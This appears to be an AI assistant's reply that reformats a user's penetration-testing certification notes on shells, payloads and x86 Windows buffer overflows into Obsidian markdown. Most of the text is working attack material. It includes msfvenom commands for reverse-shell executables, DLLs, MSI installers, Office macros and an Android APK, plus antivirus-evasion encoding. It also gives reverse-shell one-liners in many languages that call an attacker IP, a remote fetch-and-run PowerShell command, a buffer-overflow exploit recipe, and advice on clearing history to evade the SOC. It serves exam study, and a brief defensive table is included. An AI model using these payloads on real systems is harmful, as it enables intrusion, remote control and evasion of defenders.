
Here is the **"Best of Both Worlds"** version for your **Shells, Payloads, and Buffer Overflow** notes. I have preserved every single one-liner, `msfvenom` payload, and BOF step you provided, while structuring them into a clean, highly actionable Obsidian format. 

*(Note: Your text cut off at "## 4.5". I have formatted everything you provided up to that point. Just paste the rest of 4.5 whenever you're ready!)*

---

```markdown
tags:
  - cpts
  - penetration-testing
  - reverse-shells
  - payloads
  - buffer-overflow
  - post-exploitation
date: "2026-09-23"
status: complete
difficulty: advanced

# Shells, Payloads & Buffer Overflow Exploitation

> [!ABSTRACT] Goal
> Generate reliable payloads, catch reverse shells, stabilize interactive TTY sessions, and exploit memory corruption vulnerabilities (Buffer Overflows) to gain initial access or escalate privileges.

> [!CAUTION] Rule
> **⚠️ Always stabilize your shell immediately.** A dumb reverse shell will break when you run interactive commands (like `vim`, `mysql`, or `su`) or when you accidentally press `Ctrl+C`. Upgrade to a fully interactive TTY before doing any deep post-exploitation.

---

## 📋 Overview

Gaining code execution is only half the battle; maintaining a stable, interactive session is what separates a successful penetration test from a frustrating one. This guide covers the full lifecycle of shell generation: from crafting `msfvenom` payloads and executing cross-platform one-liners, to stabilizing the TTY and executing precise x86 Windows Buffer Overflows.

---

## 🎣 Phase 1: Listeners & Payload Generation

### Catching the Shell (Attack Machine)
```bash
# Basic Netcat listener
nc -lvnp 4444                          

# Recommended: Netcat with rlwrap (adds arrow key & history support)
rlwrap nc -lvnp 4444                   

# Socat listener (cleanest, fully interactive from the start)
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

### msfvenom Payload Generation
```bash
# ═══════════════════════════════════════════
# STANDARD EXECUTABLES
# ═══════════════════════════════════════════
# Linux ELF binary
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o shell.elf

# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o shell.exe

# Windows EXE with bad chars excluded (for Buffer Overflows)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -b "\x00\x0a\x0d" -f python -v shellcode

# ═══════════════════════════════════════════
# WEB & APPLICATION PAYLOADS
# ═══════════════════════════════════════════
# PHP web shell
msfvenom -p php/reverse_php LHOST=<IP> LPORT=4444 -f raw -o shell.php

# ASP web shell
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f asp -o shell.asp

# WAR file (Tomcat deployment)
msfvenom -p java/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f war -o shell.war

# Android APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -o malicious.apk

# ═══════════════════════════════════════════
# PRIVILEGE ESCALATION & INJECTION PAYLOADS
# ═══════════════════════════════════════════
# DLL (for DLL hijacking)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f dll -o malicious.dll

# MSI installer (for AlwaysInstallElevated abuse)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f msi -o privesc.msi

# HTA file (HTML Application for phishing/Windows)
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f hta-psh -o shell.hta

# VBA macro for Office documents
msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f vba -o macro.vba

# PowerShell script
msfvenom -p cmd/windows/powershell_reverse_tcp LHOST=<IP> LPORT=4444 -o shell.ps1

# ═══════════════════════════════════════════
# METERPRETER & EVASION
# ═══════════════════════════════════════════
# Meterpreter staged payloads (more features, but requires multi/handler)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o meter.exe
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o meter.elf

# Stageless Meterpreter (more reliable through firewalls – no second connection needed)
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=<IP> LPORT=443 -f exe -o meter_https.exe

# Basic AV Evasion Encoding (modern AV still catches this, but useful for legacy)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -e x64/xor_dynamic -i 10 -f exe -o encoded.exe
```

---

## 💻 Phase 2: Reverse Shell One-Liners

### Linux / Unix Shells
```bash
# Bash (Most reliable on Linux)
bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1
bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'

# Netcat (without -e flag)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <IP> 4444 >/tmp/f

# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Perl
perl -e 'use Socket;$i="<IP>";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'

# Ruby
ruby -rsocket -e'f=TCPSocket.open("<IP>",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# AWK
awk 'BEGIN {s = "/inet/tcp/0/<IP>/4444"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/stdin

# Java
r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/<IP>/4444;cat <&5 | while read line; do $line 2>&5 >&5; done"] as String[]); p.waitFor()

# Go (Write to file and execute)
echo 'package main;import("os/exec";"net");func main(){c,_:=net.Dial("tcp","<IP>:4444");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/shell.go && go run /tmp/shell.go

# xterm (display forwarding - requires X11 setup)
xterm -display <IP>:1
# Attacker runs: Xnest :1
```

### Windows Shells
```powershell
# PowerShell (Standard)
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<IP>',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# PowerShell (Base64 Encoded - avoids command line logging/length limits)
$Text = 'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(''<IP>'',4444);..."'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText =[Convert]::ToBase64String($Bytes)
powershell -EncodedCommand $EncodedText

# PowerShell ConPty Shell (Fully interactive, supports tab completion & colors)
# NOTE: Prepend 'powershell' before the command so the system knows how to execute it!
powershell IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell <IP> 4444

# Netcat (Windows version with -e flag)
nc.exe -e cmd.exe <IP> 4444

# Python (Windows)
python -c "import socket,subprocess;s=socket.socket();s.connect(('<IP>',4444));subprocess.call(['cmd.exe'],stdin=s,stdout=s,stderr=s)"

# Perl (Windows)
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"<IP>:<PORT>");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>'
```

### Web Shells
```php
# PHP
php -r '$sock=fsockopen("<IP>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

---

## 🛠️ Phase 3: Shell Stabilization (TTY Upgrades)

> [!TIP] Why Stabilize?
> A raw reverse shell lacks job control, arrow keys, and text formatting. If you run `su`, `mysql`, or `vim`, it will hang. If you press `Ctrl+C`, you will kill your own shell. Always stabilize!

### Method 1: Python PTY (Most Reliable)
```bash
# 1. Inside the dumb reverse shell:
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Background the shell:
# Press Ctrl+Z

# 3. On your attack machine terminal:
stty raw -echo; fg
# (Press Enter twice to bring the shell back to the foreground)

# 4. Inside the stabilized shell:
export TERM=xterm
export SHELL=bash
stty rows 50 cols 200    # Match your terminal size (check with: stty size on attack box)
```

### Method 2: Script (If Python is missing)
```bash
/usr/bin/script -qc /bin/bash /dev/null
# Then follow the same Ctrl+Z -> stty raw -echo -> fg steps
```

### Method 3: Socat (Cleanest - Fully interactive from the start)
```bash
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444

# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER-IP>:4444
```

---

## 💥 Phase 4: x86 Windows Buffer Overflow (BOF) Methodology

> [!INFO] Context
> Highly relevant for OSCP, eCPPT, eJPT, and legacy CPTS environments. Follow these 8 steps exactly in order using Immunity Debugger and Mona.

### The 8-Step BOF Workflow
```bash
# STEP 1: Fuzzing (Find the crash point)
# Send increasing bytes (e.g., A * 100, A * 200) until the application crashes.
python3 fuzzer.py   

# STEP 2: Create Cyclic Pattern (Find exact EIP offset)
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l <crash_length>
# Put this unique pattern in your payload, crash the app, and note the EIP hex value.

# STEP 3: Find Exact Offset
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q <EIP_hex_value>

# STEP 4: Confirm EIP Control
# Set payload to: "A" * <offset> + "BBBB" + "C" * 100
# Crash the app. EIP should show exactly 42424242 (BBBB).

# STEP 5: Find Bad Characters
# In Immunity Debugger with Mona:
!mona bytearray -b "\x00"
# Send \x01 through \xff (minus \x00) in your payload. Compare memory with bytearray.
!mona compare -f C:\mona\<app>\bytearray.bin -a <ESP address>
# Repeat until Mona says "Unmodified".

# STEP 6: Find JMP ESP (in a non-protected module)
!mona modules              
# Find a module with ASLR, DEP, and SafeSEH = False.
!mona jmp -r esp -cpb "\x00\x0a\x0d"   # Replace with your confirmed bad chars
# Note the address (e.g., 625011AF) and convert to little-endian: \xaf\x11\x50\x62

# STEP 7: Generate Shellcode
msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp LHOST=<IP> LPORT=4444 -b "\x00\x0a\x0d" -f python -v shellcode

# STEP 8: Final Exploit Assembly
# buffer = "A" * <offset>
# retn = "\xaf\x11\x50\x62"   (JMP ESP address, little-endian)
# padding = "\x90" * 16       (NOP sled to ensure shellcode executes safely)
# payload = shellcode
# buffer += retn + padding + payload
```

---

## 🧠 Phase 5: Post-Exploitation & Cleanup

### Cleanup (Crucial for OPSEC)
> [!WARNING] Don't leave your shells behind!
> - **Delete uploaded payloads:** `rm /tmp/shell.elf`, `del C:\Windows\Temp\shell.exe`.
> - **Kill orphaned processes:** If your reverse shell disconnected but the process is still running on the target, find it (`ps aux` or `tasklist`) and kill it, otherwise it will keep trying to beacon out and alert the SOC.
> - **Clear command history:** If you executed one-liners via bash history, run `history -c` or delete `~/.bash_history`.

---

## 🗺️ Exam Mental Model

```text
Shell & Payload Triage Flow
 ├── 1. Generate ➔ msfvenom (EXE/DLL/MSI) OR Web One-Liner (PHP/ASP)
 ├── 2. Catch    ➔ rlwrap nc -lvnp 4444 OR socat
 ├── 3. Stabilize➔ Python PTY spawn ➔ Ctrl+Z ➔ stty raw -echo ➔ export TERM
 ├── 4. Escalate ➔ If BOF: Fuzz ➔ Offset ➔ Bad Chars ➔ JMP ESP ➔ Shellcode
 └── 5. Persist  ➔ Move to stable SSH/WinRM, delete dropped payload files
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (EDR/Logs) | Mitigation |
|---|---|---|
| **Reverse Shells** | EDR flagging `cmd.exe`/`bash` spawned by web servers (IIS/Apache), unexpected outbound connections. | Restrict outbound internet access from web/DB servers. Use EDR to block suspicious process trees. |
| **msfvenom Payloads** | Static AV signatures, AMSI blocking PowerShell payloads, heuristic detection of encoded shellcode. | Use stageless HTTPS payloads, custom C# loaders, or Living off the Land (LoL) binaries instead of raw msfvenom. |
| **Buffer Overflows** | DEP (Data Execution Prevention) blocking stack execution, ASLR randomizing memory addresses. | Compile applications with DEP, ASLR, and SafeSEH/Stack Canaries enabled. Keep legacy software off the network. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Always use `rlwrap` or `socat`:** Catching a shell with standard `nc` means no arrow keys and no `Ctrl+C`. `rlwrap nc -lvnp 4444` is the bare minimum for a sane experience.
> 2. **Stabilize Before You Snoop:** Never try to run `mysql -u root -p` or `su` from a raw reverse shell. It will hang and you will lose your access. Always do the Python PTY upgrade first.
> 3. **Bad Characters Matter in BOF:** If your Buffer Overflow exploit crashes but EIP is correct, you almost certainly missed a bad character (like `\x0a` or `\x0d`) that truncated your shellcode. Trust Mona's `!mona compare`.
> 4. **ConPtyShell is Magic:** If you are exploiting a Windows target and have PowerShell execution, use `Invoke-ConPtyShell`. It gives you a fully interactive Windows shell with colors, tab completion, and proper resizing without needing to upgrade via messy workarounds.

---

## 🔗 Related Topics
- [[Web Application Initial Access]]
- [[Windows Privilege Escalation]]
- [[Linux Privilege Escalation]]
- [[File Transfers]]

---

## 🧪 Practice
- [ ] Catch a raw Netcat reverse shell and perform the full Python PTY stabilization sequence (`stty raw -echo`, `export TERM`).
- [ ] Generate a Windows `.exe` payload with `msfvenom` excluding `\x00`, `\x0a`, and `\x0d`, and verify it executes without AV detection on a test VM.
- [ ] Execute the `Invoke-ConPtyShell` one-liner against a Windows target and verify that tab-completion and `cls` work natively.
- [ ] Complete a full 8-step Buffer Overflow against a vulnerable app (like VulnServer or SLMail) using Immunity Debugger and Mona, from fuzzing to EIP control to shell.
```